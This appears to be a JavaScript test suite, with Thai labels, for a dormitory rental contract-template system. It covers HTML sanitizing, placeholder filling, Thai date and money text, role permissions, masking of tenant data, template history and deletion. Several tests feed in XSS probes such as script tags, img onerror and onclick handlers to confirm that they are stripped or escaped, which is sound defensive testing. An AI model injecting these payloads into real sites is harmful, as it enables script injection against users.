  fx('<p style="color:rgb(1, 2, 3);background-color:#FFF;font-size:16px;margin-left:20px;padding-left:5px;text-decoration:underline;font-style:italic;text-align:right">x</p>',
    '<p style="color:rgb(1,2,3);background-color:#fff;font-size:16px;margin-left:20px;padding-left:5px;text-decoration:underline;font-style:italic;text-align:right;">x</p>', 'style ที่ยอมรับทั้งชุดคงอยู่');
  fx('<font color="#ff0000" size="5">x</font>', '<span style="font-size:24px;color:#ff0000;">x</span>', 'font → span');
  fx('<table><tr><td colspan="2" rowspan="x" onclick="a()">x</td></tr></table>', '<table><tr><td colspan="2">x</td></tr></table>', 'colspan/rowspan เฉพาะตัวเลข');
  fx('<div class="ct-sign evil ct-a1" id="q">x</div>', '<div class="ct-sign ct-a1">x</div>', 'class เฉพาะ ct-*');
  fx('<b>x', '<b>x</b>', 'แท็กไม่ปิดถูกปิดให้');
  fx('</p>x', 'x', 'แท็กปิดลอย ๆ ถูกตัด');
  fx('a < b and c > d', 'a &lt; b and c &gt; d', '< > ในข้อความถูก escape');
  fx('&lt;script&gt;alert(1)&lt;/script&gt;', '&lt;script&gt;alert(1)&lt;/script&gt;', 'ข้อความที่เขียนว่า <script> คงเป็นข้อความ ไม่กลายเป็นแท็ก');
  fx('&#60;script&#62;', '&lt;script&gt;', 'entity ตัวเลขของ < > ถูก escape ใหม่');
  fx('&amp;lt;', '&amp;lt;', 'ถอดรหัสครั้งเดียว (ไม่ซ้อน)');
  fx('<scr\u0000ipt>alert(1)</scr\u0000ipt>x', 'x', 'ตัวควบคุมถูกลบก่อนอ่านแท็ก');
  fx('<p>{ชื่อผู้เช่า} &nbsp;ก&amp;ข</p>', '<p>{ชื่อผู้เช่า} &nbsp;ก&amp;ข</p>', 'ข้อความไทย · ช่อง {…} · &nbsp; · &amp; คงเดิม');
  fx('<h2 style="text-align:center;">สัญญา</h2><ul><li>ข้อ 1</li></ul><br><hr>', '<h2 style="text-align:center;">สัญญา</h2><ul><li>ข้อ 1</li></ul><br><hr>', 'แท็กที่ยอมรับคงอยู่');
  fx(null, '', 'null → ว่าง');
  check('ตัวกรอง: ซ้อนลึกเกิน 40 ชั้น → ตัดชั้นเกิน แท็กยังปิดครบ', (() => { const o = S('<div>'.repeat(100) + 'x' + '</div>'.repeat(100)); return [(o.match(/<div>/g) || []).length, (o.match(/<\/div>/g) || []).length]; })(), [40, 40]);
  check('ตัวกรอง: ยาว 200 KB พอดีผ่าน · เกินถูกปฏิเสธ', [S('x'.repeat(200 * 1024)).length, (() => { try { S('x'.repeat(200 * 1024 + 1)); return 'ผ่าน'; } catch (e) { return /ยาวเกินไป/.test(e.message); } })()], [200 * 1024, true]);
  check('ตัวกรอง: ข้อความที่ escape ทำให้ยาวเกิน 200 KB หลังกรอง ถูกปฏิเสธ', (() => { try { S('&'.repeat(150 * 1024)); return 'ผ่าน'; } catch (e) { return /ยาวเกินไป/.test(e.message); } })(), true);

  // ---- รายการช่อง ----
  const fl = as('contractTpl.fields');
  check('รายการช่อง: ครบ 25 ช่องตามชื่อ Horga ตามลำดับ + ช่องเพิ่มเติม · ผู้ดูอย่างเดียวใช้ไม่ได้ · ผู้แก้ไขใช้ได้', [fl.ok, fl.data.fields.length, fl.data.fields.slice(0, 5).map(f => f.name), fl.data.fields[24].name, fl.data.fields[0].token, fl.data.fields.filter(f => f.group === 'main').length, vw('contractTpl.fields').ok, ed('contractTpl.fields').ok],
    [true, 31, ['ชื่อหอพัก', 'ที่อยู่หอพัก', 'วันที่ปัจจุบัน', 'เดือน/ปีปัจจุบัน', 'ชื่อผู้เช่า'], 'ลายเซ็นผู้เช่า', '{ชื่อหอพัก}', 25, false, true]);

  // ---- วันที่/เงิน/ชื่อ ----
  check('วันที่ไทย พ.ศ.', [contractThaiDate_('2026-12-05'), contractThaiDate_('2027-01-14'), contractThaiDate_('2026-02-30x'), contractThaiDate_(''), contractThaiMonth_('2026-12-05')], ['5 ธันวาคม 2569', '14 มกราคม 2570', '', '', 'ธันวาคม 2569']);
  check('เงิน: ไม่มีเศษไม่โชว์ .00 · มีเศษโชว์ 2 ตำแหน่ง · ว่าง = ว่าง', [contractMoney_(430000), contractMoney_(430050), contractMoney_(0), contractMoney_(''), contractMoney_(null), contractMoney_(123456789)], ['4,300', '4,300.50', '0', '', '', '1,234,567.89']);
  check('ชื่อผู้เช่า: คำนำหน้าไทยติดชื่อ · อังกฤษเว้นวรรค · ไม่มีชื่อ = ว่าง', [contractPersonName_({ prefix: 'นาย', name: 'ทดสอบ' }), contractPersonName_({ prefix: 'Mr.', name: 'Test' }), contractPersonName_({ name: 'ทดสอบ' }), contractPersonName_({ prefix: 'นาย', name: '' })], ['นายทดสอบ', 'Mr. Test', 'ทดสอบ', '']);
  const fillT = contractFill_('<p>{ชื่อผู้เช่า} {ชื่อมั่ว} {  หมายเลขห้องพัก  } {ค่าน้ำ}</p>', { 'ชื่อผู้เช่า': { t: '<b>x</b> & "y"' }, 'หมายเลขห้องพัก': { t: '101' }, 'ค่าน้ำ': { t: '  ' } });
  check('เติมช่อง: escape ค่า · ช่องไม่รู้จักคงเดิม+แจ้ง · เว้นวรรคในปีกกาได้ · ค่าว่าง = จุดไข่ปลา+แจ้งขาด', [fillT.html, fillT.unknown, fillT.missing], ['<p>&lt;b&gt;x&lt;/b&gt; &amp; "y" {ชื่อมั่ว} 101 ' + CONTRACT_BLANK + '</p>', ['ชื่อมั่ว'], ['ค่าน้ำ']]);
  check('เติมช่อง: ค่าที่มี {…} อยู่ข้างในไม่ถูกเติมซ้ำ', contractFill_('{ชื่อผู้เช่า}', { 'ชื่อผู้เช่า': { t: '{หมายเลขห้องพัก}' }, 'หมายเลขห้องพัก': { t: '999' } }).html, '{หมายเลขห้องพัก}');

  // ---- แม่แบบ: ยังไม่มี → แม่แบบเริ่มต้น (ไม่เขียนข้อมูลตอนอ่าน) ----
  const l0 = ed('contractTpl.list');
  check('ยังไม่มีแม่แบบ: list = แม่แบบเริ่มต้น 1 ชุด (virtual) · อ่านแล้วตารางยังว่าง', [l0.ok, l0.data.virtual, l0.data.templates.length, l0.data.templates[0].name, l0.data.templates[0].id, readRows_(SHEETS.CONTRACT_TEMPLATES).length], [true, true, 1, 'Template ที่ 1', '', 0]);
  const g0 = ed('contractTpl.get', { id: '' });
  check('ยังไม่มีแม่แบบ: get ได้ข้อความเริ่มต้นที่ผ่านตัวกรอง (ไม่เปลี่ยนเมื่อกรอง)', [g0.ok, g0.data.template.virtual, S(g0.data.template.html) === g0.data.template.html, /\{ชื่อผู้เช่า\}/.test(g0.data.template.html)], [true, true, true, true]);
  check('ผู้ดูอย่างเดียว: list/get/preview/render ใช้ไม่ได้', [vw('contractTpl.list').ok, vw('contractTpl.get', { id: '' }).ok, vw('contractTpl.preview', {}).ok, vw('contract.render', { tenancyId: 'x' }).ok], [false, false, false, false]);
  check('ผู้แก้ไข (ไม่ใช่ผู้ดูแล): บันทึก/ลบ/ตั้งค่าเริ่มต้น/แก้ข้อความห้อง ไม่ได้', [ed('contractTpl.save', { name: 'x', html: '<p>x</p>' }).ok, ed('contractTpl.remove', { id: 'x' }).ok, ed('contractTpl.setDefault', { id: 'x' }).ok, ed('contract.saveRoomText', { tenancyId: 'x', html: '<p>x</p>' }).ok, ed('contract.resetRoomText', { tenancyId: 'x' }).ok, ed('contract.setTemplate', { tenancyId: 'x', templateId: '' }).ok, readRows_(SHEETS.CONTRACT_TEMPLATES).length], [false, false, false, false, false, false, 0]);
  const pv = ed('contractTpl.preview', { html: '<p>{ชื่อผู้เช่า}|{หมายเลขห้องพัก}|{ลายเซ็นผู้เช่า}</p><script>x</script>{ชื่อมั่ว}' });
  check('ตัวอย่าง: ใช้ข้อมูลตัวอย่างปลอม · ผ่านตัวกรอง · แจ้งช่องไม่รู้จัก · ไม่เขียนข้อมูล', [pv.ok, /นายตัวอย่าง ทดสอบดี\|101\|/.test(pv.data.html), /<script/.test(pv.data.html), pv.data.unknown, pv.data.warnings.length, readRows_(SHEETS.CONTRACT_TEMPLATES).length], [true, true, false, ['ชื่อมั่ว'], 1, 0]);

  // ---- ข้อมูลตัวอย่างปลอม: ห้อง 111 ครบ · 112 ขาดข้อมูล ----
  const setRoom = (room, o) => { const r = readRows_(SHEETS.ROOMS).filter(x => x.room === room)[0]; updateRow_(SHEETS.ROOMS, r._row, Object.assign({}, r, o)); };
  readRows_(SHEETS.ROOMS).forEach(r => updateRow_(SHEETS.ROOMS, r._row, Object.assign({}, r, { status: 'ว่าง', tenant: '', phone: '', moveIn: '' })));
  as('billBuilding.save', { values: { bill_name: 'หอพักทดสอบ', bill_address: 'ที่อยู่หอพักปลอม 99', bill_due_day: '10', bill_signer: 'เจ้าของ ปลอม' } });
  as('billRoom.save', { rooms: ['111'], patch: { rentRoom: 3500, rentFurniture: 800, elecMethod: 'คิดตามจริง', elecRate: 8, waterMethod: 'เหมาจ่ายรายเดือน', waterRate: 150 } });
  as('billRoom.save', { rooms: ['112'], patch: { rentRoom: 3000, rentFurniture: 0, elecMethod: '', waterMethod: '' } });
  const ID = '1234567890123', PH = '0800000111', AD = 'ที่อยู่ผู้เช่าปลอม 11';
  const t1 = as('tenancy.save', { record: { room: '111', tenant: { name: 'ทดสอบ หนึ่ง', idCard: ID, phone: PH, address: AD }, moveInDate: '2026-01-15', contractStart: '2026-01-15', contractMonths: 12, depositSatang: 430000, meterElecIn: '1234', meterWaterIn: '56' } });
  const t2 = as('tenancy.save', { record: { room: '112', tenant: { name: 'ผู้เช่า สอง' }, contractStart: '2026-02-01', contractMonths: 6 } });
  const tid1 = t1.data.tenancy.id, tid2 = t2.data.tenancy.id;
  check('เตรียมข้อมูล: การเข้าพัก 2 รายการ · มุมมองมี templateId/hasRoomText (ไม่มีข้อความสัญญา)', [t1.ok, t2.ok, t1.data.tenancy.templateId, t1.data.tenancy.hasRoomText, 'contractHtml' in t1.data.tenancy], [true, true, '', false, false]);

  const ALLF = '<p>{ชื่อหอพัก}|{ที่อยู่หอพัก}|{ชื่อผู้เช่า}|{หมายเลขห้องพัก}|{หมายเลขชั้นของห้องพัก}|{ระยะเวลาสัญญา}|{วันที่เริ่มต้นสัญญา}|{วันที่สิ้นสุดสัญญา}|{เงินประกันห้อง}|{เงินประกันห้องภาษาไทย}|{ค่าเช่าห้อง}|{ค่าเช่าห้องภาษาไทย}|{ค่าเช่าเฟอร์นิเจอร์}|{ค่าเช่าเฟอร์นิเจอร์ภาษาไทย}|{ค่าเช่าห้องไม่รวมค่าเฟอร์นิเจอร์}|{ค่าเช่าห้องไม่รวมค่าเฟอร์นิเจอร์ภาษาไทย}|{วันที่สิ้นสุดการชำระเงิน}|{เลขมิเตอร์ไฟฟ้าเข้าพัก}|{เลขมิเตอร์น้ำเข้าพัก}|{ค่าไฟต่อหน่วย}|{ค่าน้ำ}|{ชื่อผู้พักร่วม}|{ชื่อผู้ให้เช่า}</p>';
  const sv1 = as('contractTpl.save', { name: 'แม่แบบ ก', html: ALLF });
  check('บันทึกแม่แบบแรก: เป็นค่าเริ่มต้นอัตโนมัติ · ยังไม่มีประวัติ', [sv1.ok, sv1.data.template.isDefault, sv1.data.template.history.length, sv1.data.template.id.slice(0, 2), sv1.data.warnings], [true, true, 0, 'CT', []]);
  const ctA = sv1.data.template.id;
  const r1 = as('contract.render', { tenancyId: tid1 });
  const thaiDep = billBahtText_(430000), thaiRent = billBahtText_(430000), thaiFurn = billBahtText_(80000), thaiExc = billBahtText_(350000);
  check('เติมข้อมูลสัญญา: ค่าทุกช่อง (วันที่ พ.ศ. · เงิน · ตัวหนังสือ · ค่าห้องจาก billRoomCfg_ · ค่าไฟ/น้ำ)', [r1.ok, r1.data.html],
    [true, '<p>หอพักทดสอบ|ที่อยู่หอพักปลอม 99|ทดสอบ หนึ่ง|111|1|12 เดือน|15 มกราคม 2569|14 มกราคม 2570|4,300|' + thaiDep + '|4,300|' + thaiRent + '|800|' + thaiFurn + '|3,500|' + thaiExc + '|วันที่ 10 ของทุกเดือน|1234|56|8 บาทต่อหน่วย|เหมาจ่ายเดือนละ 150 บาท|-|เจ้าของ ปลอม</p>']);
  check('ตัวหนังสือภาษาไทยของเงินประกัน = สี่พันสามร้อยบาทถ้วน', thaiDep, 'สี่พันสามร้อยบาทถ้วน');
  check('เติมข้อมูลสัญญา: ไม่มีช่องขาด/ไม่รู้จัก · ชื่อแม่แบบ · ไม่ปิดบัง (ผู้ดูแล)', [r1.data.missing, r1.data.unknown, r1.data.templateName, r1.data.overridden, r1.data.masked], [[], [], 'แม่แบบ ก', false, false]);
  const r2 = as('contract.render', { tenancyId: tid2 });
  check('ข้อมูลขาด: รายการช่องที่ขาด + จุดไข่ปลาในสัญญา · ช่องที่ไม่มีผู้พักร่วมไม่นับขาด (เป็น -)', [r2.ok, r2.data.missing.indexOf('เงินประกันห้อง') >= 0, r2.data.missing.indexOf('เลขมิเตอร์ไฟฟ้าเข้าพัก') >= 0, contractUtilText_({ elecMethod: '' }, 'elec') === '', r2.data.missing.indexOf('ชื่อผู้พักร่วม') < 0, r2.data.html.indexOf(CONTRACT_BLANK) >= 0, r2.data.html.indexOf('|-|') >= 0], [true, true, true, true, true, true, true]);
  // ค่าที่มี < > & ในชื่อ → escape (เขียนตรงที่ตารางเพราะ UI อาจกันไว้อยู่แล้ว)
  const tnRow = readRows_(SHEETS.TENANTS).filter(x => String(x.id) === String(t1.data.tenancy.tenantId))[0];
  updateRow_(SHEETS.TENANTS, tnRow._row, Object.assign({}, tnRow, { name: '<img src=x onerror=alert(1)> & "ผู้เช่า"' }));
  const r1x = as('contract.render', { tenancyId: tid1 });
  check('ชื่อผู้เช่าที่มี < > & ถูก escape ไม่กลายเป็นแท็ก', [r1x.data.html.indexOf('<img') < 0, r1x.data.html.indexOf('&lt;img src=x onerror=alert(1)&gt; &amp; "ผู้เช่า"|111') >= 0, wellFormed(r1x.data.html)], [true, true, true]);
  updateRow_(SHEETS.TENANTS, tnRow._row, Object.assign({}, tnRow, { name: 'ทดสอบ หนึ่ง' }));
  // ผู้พักร่วม + ปิดบังข้อมูลสำหรับผู้แก้ไข
  const co = as('tenancy.addCo', { tenancyId: tid1, tenant: { name: 'ผู้พักร่วม ทดสอบ' } });
  const MASKED = '<p>{ชื่อผู้เช่า}|{หมายเลขบัตรประชาชนผู้เช่า}|{เบอร์โทรผู้เช่า}|{ที่อยู่ผู้เช่า}|{ชื่อผู้พักร่วม}|{หมายเลขห้องพัก}|{ค่าเช่าห้อง}</p>';
  as('contractTpl.save', { id: ctA, name: 'แม่แบบ ก', html: MASKED });
  const ra = as('contract.render', { tenancyId: tid1 }), re = ed('contract.render', { tenancyId: tid1 });
  check('ผู้ดูแลเห็นข้อมูลเต็ม (บัตร/โทร/ที่อยู่/ผู้พักร่วม)', [co.ok, ra.data.html, ra.data.masked], [true, '<p>ทดสอบ หนึ่ง|' + ID + '|' + PH + '|' + AD + '|ผู้พักร่วม ทดสอบ|111|4,300</p>', false]);
  check('ผู้แก้ไขเห็นแบบปิดบัง: ชื่อ/บัตร/โทร/ที่อยู่/ผู้พักร่วม ไม่หลุด · ห้อง/ค่าเช่าเห็นปกติ', [re.ok, re.data.masked, re.data.html.indexOf(ID), re.data.html.indexOf(PH), re.data.html.indexOf('ที่อยู่ผู้เช่าปลอม'), re.data.html.indexOf('ทดสอบ หนึ่ง'), re.data.html.indexOf('ผู้พักร่วม ทดสอบ'), /\|111\|4,300<\/p>$/.test(re.data.html), re.data.maskedFields.length > 0],
    [true, true, -1, -1, -1, -1, -1, true, true]);
  check('ผู้แก้ไขเห็นแบบปิดบัง: ชื่อ/เบอร์ใช้กติกา 2a · เลขบัตร = ไม่มีเลยแม้ 4 ตัวท้าย (จุดไข่ปลา ไม่นับเป็นช่องขาด)', [re.data.html.indexOf(horgaMaskName_('ทดสอบ หนึ่ง')) >= 0, re.data.html.indexOf(horgaMaskDigits_(PH)) >= 0, re.data.html.indexOf('0123') < 0, re.data.html.indexOf('|' + CONTRACT_BLANK + '|') >= 0, re.data.missing.indexOf('หมายเลขบัตรประชาชนผู้เช่า')], [true, true, true, true, -1]);

  // ---- ตัวกรองทำงานซ้ำตอนเติมข้อมูล (กันข้อมูลที่ถูกเขียน/กู้จากไฟล์สำรองโดยไม่ผ่านตัวกรอง) ----
  const rowA = findRow_(SHEETS.CONTRACT_TEMPLATES, ctA);
  updateRow_(SHEETS.CONTRACT_TEMPLATES, rowA._row, Object.assign({}, rowA, { html: '<p onclick="alert(1)">{หมายเลขห้องพัก}</p><script>alert(2)</script><img src=x onerror=alert(3)>' }));
  const rx = as('contract.render', { tenancyId: tid1 });
  check('ข้อความแม่แบบที่ถูกเขียนตรง (ข้ามตัวกรอง): ตอนเติมข้อมูลถูกกรองอีกรอบ', [rx.data.html], ['<p>111</p>']);
  updateRow_(SHEETS.CONTRACT_TEMPLATES, rowA._row, Object.assign({}, rowA, { html: ALLF }));

  // ---- แม่แบบหลายชุด · ค่าเริ่มต้น · ประวัติ 10 รุ่น ----
  const sv2 = as('contractTpl.save', { name: 'แม่แบบ ข', html: '<p>ข {หมายเลขห้องพัก}</p>' });
  const ctB = sv2.data.template.id;
  check('แม่แบบที่สอง (ไม่ตั้งค่าเริ่มต้น): ไม่แย่งค่าเริ่มต้น', [sv2.ok, sv2.data.template.isDefault, as('contractTpl.list').data.defaultId === ctA, as('contractTpl.list').data.virtual], [true, false, true, false]);
  const sv3 = as('contractTpl.save', { name: 'แม่แบบ ค', html: '<p>ค</p>', isDefault: true });
  const ctC = sv3.data.template.id;
  const defs = () => readRows_(SHEETS.CONTRACT_TEMPLATES).filter(x => x.isDefault === true).map(x => x.id);
  check('สร้างพร้อมตั้งเป็นค่าเริ่มต้น: มีค่าเริ่มต้นได้ชุดเดียว', [defs()], [[ctC]]);
  check('ตั้งค่าเริ่มต้นสลับ: ชุดเดียวเสมอ · ผู้แก้ไขทำไม่ได้', [as('contractTpl.setDefault', { id: ctB }).ok, defs(), ed('contractTpl.setDefault', { id: ctA }).ok, defs()], [true, [ctB], false, [ctB]]);
  as('contractTpl.setDefault', { id: ctA });
  check('ชื่อแม่แบบว่างปฏิเสธ · ชื่อยาวเกินปฏิเสธ · id ไม่มีอยู่ปฏิเสธ', [as('contractTpl.save', { name: '  ', html: '<p>x</p>' }).ok, as('contractTpl.save', { name: 'ก'.repeat(81), html: '<p>x</p>' }).ok, as('contractTpl.save', { id: 'CT-NOPE', name: 'x', html: '<p>x</p>' }).ok], [false, false, false]);
  check('บันทึกข้อความเกิน 200 KB ผ่าน API ถูกปฏิเสธ · ตารางไม่เปลี่ยน', [as('contractTpl.save', { id: ctB, name: 'แม่แบบ ข', html: 'x'.repeat(200 * 1024 + 1) }).ok, findRow_(SHEETS.CONTRACT_TEMPLATES, ctB).html], [false, '<p>ข {หมายเลขห้องพัก}</p>']);
  const sv4 = as('contractTpl.save', { id: ctB, name: 'แม่แบบ ข', html: '<p onclick=x()>ข2 {หมายเลขห้องพัก}</p><script>1</script>' });
  check('แก้แม่แบบ: บันทึกฉบับที่กรองแล้ว · ประวัติเก็บรุ่นก่อน 1 รุ่น (มีเวลา/ผู้แก้)', [sv4.ok, sv4.data.template.html, sv4.data.template.history.length, !!sv4.data.template.history[0].at, 0], [true, '<p>ข2 {หมายเลขห้องพัก}</p>', 1, true, 0]);
  check('แก้โดยไม่เปลี่ยนข้อความ (เปลี่ยนแค่ชื่อ): ไม่เพิ่มประวัติ', [as('contractTpl.save', { id: ctB, name: 'แม่แบบ ข (ใหม่)', html: '<p>ข2 {หมายเลขห้องพัก}</p>' }).data.template.history.length], [1]);
  for (let i = 3; i <= 14; i++) as('contractTpl.save', { id: ctB, name: 'แม่แบบ ข (ใหม่)', html: '<p>ข' + i + ' {หมายเลขห้องพัก}</p>' });
  const gB = as('contractTpl.get', { id: ctB, historyIndex: 0 }), gB9 = as('contractTpl.get', { id: ctB, historyIndex: 9 });
  check('ประวัติเก็บ 10 รุ่นล่าสุด (เก่าสุดหลุดก่อน) · ดูรุ่นเก่าได้ (ผ่านตัวกรอง)', [gB.data.template.history.length, gB.data.historyHtml, gB9.data.historyHtml, gB9.data.template.html, as('contractTpl.get', { id: ctB, historyIndex: 10 }).ok], [10, '<p>ข4 {หมายเลขห้องพัก}</p>', '<p>ข13 {หมายเลขห้องพัก}</p>', '<p>ข14 {หมายเลขห้องพัก}</p>', false]);
  // ประวัติไม่ทำให้แถวเกินงบ (แถว SQLite ≤ 2 MB)
  const big = '<p>' + 'ก'.repeat(190000) + '</p>';
  for (let i = 0; i < 6; i++) as('contractTpl.save', { id: ctB, name: 'แม่แบบ ข (ใหม่)', html: big.replace('<p>', '<p>' + i) });
  const rowB = findRow_(SHEETS.CONTRACT_TEMPLATES, ctB), sizeB = String(rowB.html).length + String(rowB.history).length;
  check('ข้อความใหญ่ + ประวัติ: แถวไม่เกินงบ (ตัดรุ่นเก่าสุดออก) · ข้อความปัจจุบันครบ', [sizeB < 1000000, rowB.html.length, JSON.parse(rowB.history).length > 0 && JSON.parse(rowB.history).length < 10], [true, big.length + 1, true]);
  as('contractTpl.save', { id: ctB, name: 'แม่แบบ ข (ใหม่)', html: '<p>ข {หมายเลขห้องพัก}</p>' });
  check('จำกัดจำนวนแม่แบบ 50 ชุด', (() => { let n = readRows_(SHEETS.CONTRACT_TEMPLATES).length; let last; while (n < 50) { last = as('contractTpl.save', { name: 'เติม ' + n, html: '<p>x</p>' }); n++; } return [readRows_(SHEETS.CONTRACT_TEMPLATES).length, as('contractTpl.save', { name: 'ชุดที่ 51', html: '<p>x</p>' }).ok]; })(), [50, false]);
  // เก็บกวาดชุดเติม
  readRows_(SHEETS.CONTRACT_TEMPLATES).filter(x => /^เติม /.test(x.name)).forEach(x => deleteRow_(SHEETS.CONTRACT_TEMPLATES, x._row, x));

  // ---- เลือกแม่แบบรายการเข้าพัก · ข้อความเฉพาะห้อง ----
  const rd = as('contract.render', { tenancyId: tid2 });
  check('ไม่ได้เลือกแม่แบบ: ใช้ค่าเริ่มต้น', [rd.data.templateId === ctA, rd.data.templateName], [true, 'แม่แบบ ก']);
  const st = as('contract.setTemplate', { tenancyId: tid2, templateId: ctB });
  const rs = as('contract.render', { tenancyId: tid2 });
  check('เลือกแม่แบบ: เปลี่ยนที่ใช้พิมพ์ · มุมมองมี templateId · ประวัติการเข้าพักจดไว้', [st.ok, st.data.tenancy.templateId === ctB, rs.data.html, findRow_(SHEETS.TENANCIES, tid2).history.indexOf('เลือกแม่แบบสัญญา') >= 0], [true, true, '<p>ข 112</p>', true]);
  check('เลือกแม่แบบที่ไม่มี → ปฏิเสธ · ผู้แก้ไขทำไม่ได้ · การเข้าพักไม่มี → ปฏิเสธ', [as('contract.setTemplate', { tenancyId: tid2, templateId: 'CT-NOPE' }).ok, ed('contract.setTemplate', { tenancyId: tid2, templateId: ctA }).ok, as('contract.setTemplate', { tenancyId: 'TN-NOPE', templateId: ctA }).ok], [false, false, false]);
  const rt = as('contract.saveRoomText', { tenancyId: tid2, html: '<p style="text-align:center" onclick=x()>เฉพาะห้อง {หมายเลขห้องพัก} {ชื่อมั่ว}</p><script>x</script>' });
  const rr = as('contract.render', { tenancyId: tid2 });
  check('ข้อความเฉพาะห้อง: บันทึกฉบับที่กรองแล้ว · เตือนช่องไม่รู้จัก · ใช้แทนแม่แบบ · บอกว่าแก้เฉพาะห้อง', [rt.ok, rt.data.tenancy.hasRoomText, rt.data.warnings.length, rr.data.html, rr.data.overridden, rr.data.unknown],
    [true, true, 1, '<p style="text-align:center;">เฉพาะห้อง 112 {ชื่อมั่ว}</p>', true, ['ชื่อมั่ว']]);
  const rowT2 = findRow_(SHEETS.TENANCIES, tid2);
  check('ข้อความเฉพาะห้อง: เก็บเวลา/ผู้แก้ · ไม่หลุดไปกับมุมมองการเข้าพัก (ไม่มี contractHtml) · ประวัติการเข้าพักจดไว้', [!!rowT2.contractHtmlAt, 0, 'contractHtml' in rt.data.tenancy, rowT2.history.indexOf('แก้ข้อความสัญญาเฉพาะห้อง') >= 0], [true, 0, false, true]);
  check('ข้อความเฉพาะห้อง: ว่าง/มีแต่แท็กปฏิเสธ · เกินขนาดปฏิเสธ · ผู้แก้ไขทำไม่ได้', [as('contract.saveRoomText', { tenancyId: tid2, html: '<p> </p><br>' }).ok, as('contract.saveRoomText', { tenancyId: tid2, html: '<script>x</script>' }).ok, as('contract.saveRoomText', { tenancyId: tid2, html: 'x'.repeat(200 * 1024 + 1) }).ok, ed('contract.saveRoomText', { tenancyId: tid2, html: '<p>x</p>' }).ok, findRow_(SHEETS.TENANCIES, tid2).contractHtml], [false, false, false, false, '<p style="text-align:center;">เฉพาะห้อง {หมายเลขห้องพัก} {ชื่อมั่ว}</p>']);
  const rr2 = as('contract.resetRoomText', { tenancyId: tid2 });
  const rb = as('contract.render', { tenancyId: tid2 });
  check('กลับไปใช้แม่แบบ: ล้างข้อความเฉพาะห้อง · กลับมาใช้แม่แบบที่เลือกไว้ · ผู้แก้ไขทำไม่ได้', [rr2.ok, rr2.data.tenancy.hasRoomText, rb.data.overridden, rb.data.html, ed('contract.resetRoomText', { tenancyId: tid2 }).ok, findRow_(SHEETS.TENANCIES, tid2).contractHtml], [true, false, false, '<p>ข 112</p>', false, '']);
  const rowT2b = findRow_(SHEETS.TENANCIES, tid2);
  updateRow_(SHEETS.TENANCIES, rowT2b._row, Object.assign({}, rowT2b, { contractHtml: '<p onclick=x()>{หมายเลขห้องพัก}</p><script>1</script>' }));
  check('ข้อความเฉพาะห้องที่ถูกเขียนตรง (ข้ามตัวกรอง): ตอนเติมข้อมูลถูกกรองอีกรอบ', as('contract.render', { tenancyId: tid2 }).data.html, '<p>112</p>');
  as('contract.resetRoomText', { tenancyId: tid2 });

  // ---- ลบ/ซ่อนแม่แบบ ----
  check('ลบแม่แบบค่าเริ่มต้น (ขณะมีชุดอื่น) ไม่ได้ · ผู้แก้ไขลบไม่ได้', [as('contractTpl.remove', { id: ctA }).ok, ed('contractTpl.remove', { id: ctB }).ok, as('contractTpl.remove', { id: 'CT-NOPE' }).ok, readRows_(SHEETS.CONTRACT_TEMPLATES).length], [false, false, false, 3]);
  const rmB = as('contractTpl.remove', { id: ctB });
  check('แม่แบบที่มีการเข้าพักเลือกใช้อยู่: ลบ = ซ่อนแทน (ข้อมูลไม่หาย) · ยังพิมพ์สัญญาของห้องนั้นได้', [rmB.ok, rmB.data.removed, rmB.data.archived, findRow_(SHEETS.CONTRACT_TEMPLATES, ctB).archived, as('contract.render', { tenancyId: tid2 }).data.html, as('contractTpl.list').data.templates.filter(x => x.id === ctB)[0].inUse], [true, false, true, true, '<p>ข 112</p>', 1]);
  check('แม่แบบที่ซ่อนแล้ว: เลือกใหม่ไม่ได้ · ตั้งเป็นค่าเริ่มต้นไม่ได้ · ห้องที่ใช้อยู่เลือกชุดเดิมซ้ำได้', [as('contract.setTemplate', { tenancyId: tid1, templateId: ctB }).ok, as('contractTpl.setDefault', { id: ctB }).ok, as('contract.setTemplate', { tenancyId: tid2, templateId: ctB }).ok], [false, false, true]);
  const rmC = as('contractTpl.remove', { id: ctC });
  check('แม่แบบที่ไม่มีใครใช้: ลบจริง', [rmC.ok, rmC.data.removed, readRows_(SHEETS.CONTRACT_TEMPLATES).filter(x => x.id === ctC).length], [true, true, 0]);
  as('contract.setTemplate', { tenancyId: tid2, templateId: '' });
  check('เลิกเลือกแม่แบบ (ค่าว่าง) = กลับไปใช้ค่าเริ่มต้น', [as('contract.render', { tenancyId: tid2 }).data.templateId === ctA], [true]);
  check('ชุดสุดท้ายที่มองเห็น (เป็นค่าเริ่มต้น) ที่ยังมีห้องใช้อยู่: ซ่อน/ลบไม่ได้ (ข้อความชัดเจน) · ไม่ถูกซ่อน', (() => {
    as('contractTpl.setDefault', { id: ctA }); as('contract.setTemplate', { tenancyId: tid2, templateId: ctA });
    as('contractTpl.save', { id: ctB, name: 'แม่แบบ ข (ใหม่)', html: '<p>x</p>', archived: false });
    readRows_(SHEETS.CONTRACT_TEMPLATES).filter(x => x.id !== ctA).forEach(x => deleteRow_(SHEETS.CONTRACT_TEMPLATES, x._row, x));
    const r = as('contractTpl.remove', { id: ctA }), sv = as('contractTpl.save', { id: ctA, name: 'แม่แบบ ก', html: '<p>x</p>', archived: true });
    return [r.ok, /อย่างน้อย 1 ชุด/.test(r.error || ''), sv.ok, findRow_(SHEETS.CONTRACT_TEMPLATES, ctA).archived, as('contractTpl.list').data.templates.length];
  })(), [false, true, false, false, 1]);
  check('เหลือแต่ชุดที่ซ่อนอยู่: ลบชุดที่มองเห็นสุดท้ายไม่ได้ (ไม่ทำให้ไม่มีแม่แบบให้ใช้) · ลบได้เมื่อไม่มีแถวอื่นเลย', (() => {
    as('contract.setTemplate', { tenancyId: tid2, templateId: '' });
    const hid = insertRow_(SHEETS.CONTRACT_TEMPLATES, { id: 'CT-HID1', name: 'ซ่อนไว้', html: '<p>h</p>', isDefault: false, archived: true, createdAt: '', createdBy: '', updatedAt: '', updatedBy: '', history: '[]' });
    const r1 = as('contractTpl.remove', { id: ctA });
    deleteRow_(SHEETS.CONTRACT_TEMPLATES, findRow_(SHEETS.CONTRACT_TEMPLATES, 'CT-HID1')._row, findRow_(SHEETS.CONTRACT_TEMPLATES, 'CT-HID1'));
    const r2 = as('contractTpl.remove', { id: ctA });
    return [r1.ok, r2.ok, r2.ok && r2.data.removed, as('contractTpl.list').data.virtual];
  })(), [false, true, true, true]);
